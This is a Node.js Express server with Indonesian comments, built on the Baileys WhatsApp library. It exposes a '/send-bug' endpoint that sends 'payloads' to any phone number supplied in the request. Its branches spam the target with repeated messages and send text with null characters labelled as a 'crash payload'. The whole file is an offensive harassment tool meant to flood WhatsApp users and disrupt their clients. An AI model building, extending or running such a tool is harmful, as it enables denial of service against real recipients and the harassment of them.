const express = require('express');
const cors = require('cors');
const makeWASocket = require('@whiskeysockets/baileys').default;
const { useMultiFileAuthState, DisconnectReason } = require('@whiskeysockets/baileys');
const { Boom } = require('@hapi/boom');
const qrcode = require('qrcode-terminal');
const pino = require('pino');

const app = express();
app.use(cors());
app.use(express.json());

let sock = null;
let isConnected = false;

// ============ KONEKSI KE WHATSAPP ============
async function connectToWhatsApp() {
    const { state, saveCreds } = await useMultiFileAuthState('auth_info_baileys');
    
    sock = makeWASocket({
        auth: state,
        printQRInTerminal: true,
        logger: pino({ level: 'silent' }),
    });

    sock.ev.on('connection.update', (update) => {
        const { connection, lastDisconnect, qr } = update;
        
        if (qr) {
            console.log('Scan QR Code di bawah ini dengan WhatsApp:');
            qrcode.generate(qr, { small: true });
        }
        
        if (connection === 'close') {
            const shouldReconnect = (lastDisconnect?.error)?.output?.statusCode !== DisconnectReason.loggedOut;
            console.log('Koneksi terputus. Reconnect:', shouldReconnect);
            if (shouldReconnect) {
                connectToWhatsApp();
            }
        } else if (connection === 'open') {
            console.log('✅ WhatsApp Terhubung!');
            isConnected = true;
        }
    });

    sock.ev.on('creds.update', saveCreds);
}

// ============ API ENDPOINTS ============
app.get('/status', (req, res) => {
    res.json({ connected: isConnected });
});

// Kirim bug ke nomor target
app.post('/send-bug', async (req, res) => {
    const { target, payload, type, sender } = req.body;
    
    if (!isConnected) {
        return res.status(503).json({ error: 'WhatsApp belum terhubung' });
    }
    
    if (!target) {
        return res.status(400).json({ error: 'Target required' });
    }

    try {
        // Format nomor ke JID WhatsApp
        const jid = target.replace(/[^0-9]/g, '') + '@s.whatsapp.net';
        
        let message = '';
        
        // Eksekusi Payload
        if (payload.includes('[DELAY]')) {
            for (let i = 0; i < 10; i++) {
                await sock.sendMessage(jid, { text: 'SPAM PAYLOAD' });
                await new Promise(r => setTimeout(r, 100));
            }
            message = 'Delay payload terkirim';
        } else if (payload.includes('\u0000')) {
            await sock.sendMessage(jid, { text: payload });
            message = 'Crash payload terkirim';
        } else {
            await sock.sendMessage(jid, { text: payload });
            message = 'Payload terkirim';
        }
        
        res.json({ 
            success: true, 
            message: message,
            target: jid,
            payload: payload,
            sender: sender || 'Unknown'
        });
        
    } catch (error) {
        console.error('Error send bug:', error);
        res.status(500).json({ 
            error: error.message,
            success: false 
        });
    }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`🚀 AX-DEV API berjalan di port ${PORT}`);
    connectToWhatsApp();
});
